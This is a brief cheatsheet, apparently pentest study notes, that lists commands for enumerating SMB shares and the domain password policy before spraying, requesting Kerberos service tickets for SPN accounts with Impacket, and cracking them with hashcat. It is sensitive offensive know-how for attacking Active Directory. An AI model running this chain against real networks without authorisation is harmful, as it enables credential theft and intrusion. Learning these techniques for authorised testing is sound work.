# Cheatsheet: Shares and Service Accounts

| Command | Description |
|---|---|
| `nxc smb <ip> -u <user> -p <password> --shares` | List shares |
| `nxc smb <ip> -u <user> -p <password> --pass-pol` | Password policy, before any spraying |
| `impacket-GetUserSPNs -dc-ip <ip> <domain>/<user>:<password> -request` | Service tickets of every account with SPN |
| `hashcat -m 13100 <file> <wordlist>` | Crack service tickets |
